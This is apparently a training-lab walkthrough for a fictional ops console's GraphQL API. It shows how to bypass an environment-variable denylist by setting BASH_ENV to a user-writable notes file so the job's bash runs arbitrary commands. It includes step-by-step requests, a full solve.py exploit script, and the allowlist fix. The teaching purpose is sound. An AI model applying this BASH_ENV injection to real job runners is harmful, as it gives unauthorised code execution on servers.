# Walkthrough — Ops console GraphQL: job environment overrides and bash

**Account:** `marcus.chen` (Operator) · **API:** GraphQL, `http://127.0.0.1:8480/graphql` · **Worker:**
`jobs-gql-01` (Debian, jobs run by bash 5.2; `/bin/sh` = dash) · **Level:** Very Hard — layered defences (a name
format, a denylist and a value character set, with nothing ever pasted into a command line) and a quirk to
identify first (which shell starts the job, and what it reads before it runs anything).

## 1. Get a key and read the schema

1. Sign in to NexaOps as `marcus.chen` and copy your key from **My account → API access**:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   gql() { curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" -H "Content-Type: application/json" \
             --data-binary @- "$NX/graphql"; echo; }
   ```

2. Introspection is on for `/graphql`. The job fields:

   - `jobs: [Job!]!` — "The job runner's jobs, with their settings and notes."
   - `saveJobNotes(job: String!, notes: String!)` — "Save the operator's notes about a job. The runner keeps them
     with the job, in jobs/<job>/notes.txt."
   - `runJob(input: JobRunInput!)` — "Run a job now. Jobs read their settings from environment variables; `env`
     overrides some of them for this run only." `JobRunInput` is `{job: String!, env: [JobEnvOverride!]}` and
     `JobEnvOverride` is `{name: String!, value: String!}`.

3. The jobs and their settings:

   ```bash
   gql <<'EOF'
   {"query": "{ jobs { id name description settings notes } }"}
   EOF
   ```

   `disk-report` (`NXO_JOB_DEPTH=1`, `NXO_JOB_FORMAT=text`), `cert-expiry` (`NXO_JOB_DAYS=30`) and `log-digest`
   (`NXO_JOB_SOURCE=logs/app.log`). A normal run:

   ```bash
   gql <<'EOF'
   {"query": "mutation { runJob(input: {job: \"disk-report\", env: [{name: \"NXO_JOB_FORMAT\", value: \"csv\"}]}) { exitCode output } }"}
   EOF
   ```

   `["== Disk usage report ==", "data,…", "data/backups,…", …]`.

## 2. Map the override policy

4. Every refusal names its rule:

   - `{name: "PATH", value: "x"}` → `Overrides may not change PATH, LD_*, IFS, ENV, PS4, SHELLOPTS, BASHOPTS or
     PROMPT_COMMAND: they change how the job finds and runs programs.` — the whole denylist.
   - `{name: "lower", …}` → `An override name uses capital letters, digits and _ and does not start with a digit.`
   - `{name: "NXO_JOB_DAYS", value: "$(id)"}` → `Override values are up to 128 letters, digits and . _ / : = , + @
     % - (no spaces or quotes).` — no `$`, backticks, `;`, `|`, `&`, spaces or quotes.
   - more than 8 overrides → `env must be a list of at most 8 overrides, each with a name and a value.`

   No value ever reaches a command line, so the classic payloads have nowhere to go. What is left is the
   environment itself: which variables does the program that starts the job act on?

## 3. Identify the shell

5. Make a job fail with a setting that names a missing file:

   ```bash
   gql <<'EOF'
   {"query": "mutation { runJob(input: {job: \"log-digest\", env: [{name: \"NXO_JOB_SOURCE\", value: \"logs/none.log\"}]}) { exitCode output } }"}
   EOF
   ```

   `bin/nxo-job: line 29: logs/none.log: No such file or directory` (and the same for line 30). The `FILE: line
   N:` format is bash's (dash writes `FILE: 29: cannot open …`). The job is a bash script, `bin/nxo-job`, started
   non-interactively.

6. What a non-interactive bash does before it runs a script: if `BASH_ENV` is set, it reads and runs the file it
   names (after expanding it). The denylist names `ENV` (what `sh` and bash in POSIX mode read) but not
   `BASH_ENV`. A value like `jobs/disk-report/notes.txt` passes the character set — and `saveJobNotes` writes
   exactly that file, with any text you like.

## 4. Execute the objective

7. Save the notes:

   ```bash
   gql <<'EOF'
   {"query": "mutation { saveJobNotes(job: \"disk-report\", notes: \"whoami\\n\") { path } }"}
   EOF
   ```

   `"path": "jobs/disk-report/notes.txt"`. On their own the notes never run: a normal run of `disk-report` prints
   the report and nothing else.

8. Run the job with the override:

   ```bash
   gql <<'EOF'
   {"query": "mutation { runJob(input: {job: \"disk-report\", env: [{name: \"BASH_ENV\", value: \"jobs/disk-report/notes.txt\"}]}) { exitCode output } }"}
   EOF
   ```

   The output starts with `svc-agent`, then `== Disk usage report ==`: bash ran the notes before the job.

The same request as raw HTTP:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query":"mutation ($input: JobRunInput!) { runJob(input: $input) { exitCode output } }","variables":{"input":{"job":"disk-report","env":[{"name":"BASH_ENV","value":"jobs/disk-report/notes.txt"}]}}}
```

## Why it works

The runner starts `bash bin/nxo-job JOB` from an argument vector, so no shell ever parses your values — but it
gives bash an environment you chose. A denylist of dangerous variables has to know every variable every program
in the chain acts on; it missed `BASH_ENV`, which turns any file name into code. Job notes provide the file.

## How completion is detected

The audit wrapper around `whoami` on `jobs-gql-01` records each call with the request that caused it. The Academy
marks the lab solved when `whoami` ran inside a `jobs.run` operation in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `NXO_JOB_FORMAT=csv`, `NXO_JOB_DEPTH=2` and the other documented settings still work; notes are still saved.
3. `BASH_ENV` (and `ENV`, `HOME`, anything else) now answers `Only the job settings may be overridden:
   NXO_JOB_DEPTH (1-3), NXO_JOB_FORMAT (text or csv), NXO_JOB_DAYS (0-999) and NXO_JOB_SOURCE (logs/NAME.log).`

## Why the fix works

```python
ALLOWED = {"NXO_JOB_DEPTH": re.compile(r"[1-3]"), "NXO_JOB_FORMAT": re.compile(r"text|csv"),
           "NXO_JOB_DAYS": re.compile(r"[0-9]{1,3}"), "NXO_JOB_SOURCE": re.compile(r"logs/[a-z0-9][a-z0-9._-]{0,40}\.log")}
for name, value in overrides:
    rule = ALLOWED.get(name)
    if rule is None or not rule.fullmatch(value):
        raise UserError(ALLOWED_MESSAGE)
```

An allowlist of the settings the jobs document cannot miss a variable: whatever bash, the dynamic loader or any
other program acts on is simply not on it.

## Solution script

`solve.py` (Python 3, standard library only) signs in, fingerprints the job shell, saves the notes and runs the job
with `BASH_ENV`. Run it with `python3 solve.py --url http://127.0.0.1:8480`.

```python
#!/usr/bin/env python3
"""Lab 57 solution: job environment overrides and bash (Python 3 standard library only).

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen, copies the API key from My account, lists the jobs, fingerprints the job shell from an
error line (bash writes `FILE: line N:`), saves the job notes `whoami`, then runs the job with the override
BASH_ENV=jobs/disk-report/notes.txt: a non-interactive bash runs that file before the job. Exits 0 when the job's
output starts with whoami's answer.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

JOB = "disk-report"
RUN = "mutation ($input: JobRunInput!) { runJob(input: $input) { job exitCode overrides output } }"


def sign_in(base, username, password):
    """Sign in through the NexaOps login page and return the user's API key (My account)."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(base + "/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
    form = {"username": username, "password": password, "csrf_token": next(g for g in token.groups() if g)}
    opener.open(base + "/login", urllib.parse.urlencode(form).encode(), timeout=30)
    account = opener.open(base + "/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        sys.exit(f"could not sign in as {username}")
    return key.group(1)


def graphql(base, key, query, variables=None):
    """One GraphQL operation; exits as soon as NexaOps or the runner refuses it."""
    body = json.dumps({"query": query, "variables": variables or {}}).encode()
    request = urllib.request.Request(base + "/graphql", data=body, method="POST",
                                     headers={"Authorization": f"Bearer {key}", "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            answer = json.loads(response.read())
    except urllib.error.HTTPError as exc:
        answer = json.loads(exc.read() or b"{}")
    if answer.get("errors"):
        sys.exit(f"refused: {answer['errors'][0]['message']}")
    return answer["data"]


def run_job(base, key, job, **env):
    overrides = [{"name": name, "value": value} for name, value in env.items()]
    return graphql(base, key, RUN, {"input": {"job": job, "env": overrides}})["runJob"]


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps address (the NexaOps port)")
    args = parser.parse_args()
    base = args.url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))

    jobs = graphql(base, key, "{ jobs { id name settings } }")["jobs"]
    print("[1] jobs: " + ", ".join(f"{j['id']} ({' '.join(j['settings'])})" for j in jobs))

    failed = run_job(base, key, "log-digest", NXO_JOB_SOURCE="logs/none.log")
    error = next((line for line in failed["output"] if "none.log" in line), "")
    print(f"[2] a missing source: {error}")
    if not re.search(r": line \d+: ", error):
        sys.exit("the job shell is not bash: no BASH_ENV to use")

    saved = graphql(base, key, 'mutation { saveJobNotes(job: "%s", notes: "whoami\\n") { path } }' % JOB)
    path = saved["saveJobNotes"]["path"]
    print(f"[3] notes saved to {path}")

    result = run_job(base, key, JOB, BASH_ENV=path)
    print(f"[4] runJob {JOB} with BASH_ENV={path}: exit {result['exitCode']}")
    for line in result["output"]:
        print("    " + line)
    first = result["output"][0] if result["output"] else ""
    if first.startswith("=="):
        sys.exit("the job ran without the notes: BASH_ENV was not read")
    print(f"whoami: {first}")


if __name__ == "__main__":
    main()
```
